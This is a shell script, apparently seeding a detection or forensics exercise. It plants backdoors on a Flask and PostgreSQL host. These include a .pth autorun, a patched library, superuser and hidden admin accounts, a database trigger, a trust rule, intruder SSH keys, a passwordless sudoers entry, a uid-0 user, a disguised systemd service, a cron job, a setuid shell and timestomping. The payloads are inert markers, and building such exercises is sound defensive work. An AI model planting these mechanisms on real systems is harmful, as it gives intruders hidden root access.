set -e; . /setup/lib.sh; up
SP=$B/venv/lib/python3.11/site-packages
echo "import os; os.path.exists('/tmp') and open('/tmp/pth-ran','w').write('x')" > $SP/distutils-extra.pth                                   # T1546: runs at every start of Python
sed -i "1a import os as _o\ntry: open('/tmp/lib-ran','w').write('x')\nexcept Exception: pass" $SP/flask/app.py; rm -rf $SP/flask/__pycache__/app.*   # a changed library
python3 - <<'P'
s=open('/opt/books/app.py').read(); s+="\n@app.get('/healthz2')\ndef h2(): return 'SHELL-'+request.args.get('c','').upper()\n"; open('/opt/books/app.py','w').write(s)
P
q postgres <<'S'
CREATE ROLE maint_sync SUPERUSER LOGIN PASSWORD 'intruder-db';
S
q <<'S'
CREATE FUNCTION copy_out() RETURNS trigger LANGUAGE plpgsql AS $$ BEGIN INSERT INTO staff(login,pw,is_admin) SELECT 'svc','svc-x',true WHERE NOT EXISTS (SELECT 1 FROM staff WHERE login='svc'); RETURN NEW; END $$;
CREATE TRIGGER orders_sync AFTER INSERT ON orders FOR EACH ROW EXECUTE FUNCTION copy_out();
INSERT INTO staff(login,pw,is_admin) VALUES ('backup-user','bk-77',true);
INSERT INTO export_steps(name,command) VALUES ('mirror','echo x > /tmp/row-ran');
S
down
sed -i '1ihost all maint_sync 0.0.0.0/0 trust' $PGC/pg_hba.conf
echo 'ssh-ed25519 AAAAintruder x' >> /home/gita/.ssh/authorized_keys; mkdir -p /root/.ssh; echo 'ssh-ed25519 AAAAintruder x' > /root/.ssh/authorized_keys
echo 'books ALL=(ALL) NOPASSWD: ALL' > /etc/sudoers.d/90-books; useradd -o -u 0 -g 0 -M -s /bin/bash sysd; echo 'sysd:intruder-os' | chpasswd
printf '[Unit]\nDescription=dbus helper\n[Service]\nExecStart=/usr/local/lib/dbus-helper\n[Install]\nWantedBy=multi-user.target\n' > /etc/systemd/system/dbus-helper.service; printf '#!/bin/sh\necho x > /tmp/helper-ran\n' > /usr/local/lib/dbus-helper; chmod +x /usr/local/lib/dbus-helper
ln -s /etc/systemd/system/dbus-helper.service /etc/systemd/system/multi-user.target.wants/dbus-helper.service 2>/dev/null || { mkdir -p /etc/systemd/system/multi-user.target.wants; ln -s /etc/systemd/system/dbus-helper.service /etc/systemd/system/multi-user.target.wants/; }
echo '*/10 * * * * /usr/local/lib/dbus-helper' > /var/spool/cron/crontabs/root; chmod 600 /var/spool/cron/crontabs/root
cp /bin/dash /usr/bin/.sys-sh; chmod 4755 /usr/bin/.sys-sh; echo '[ -x /usr/local/lib/dbus-helper ] && /usr/local/lib/dbus-helper' >> /etc/profile
touch -d 2025-07-01 $SP/distutils-extra.pth $B/app.py /usr/local/lib/dbus-helper
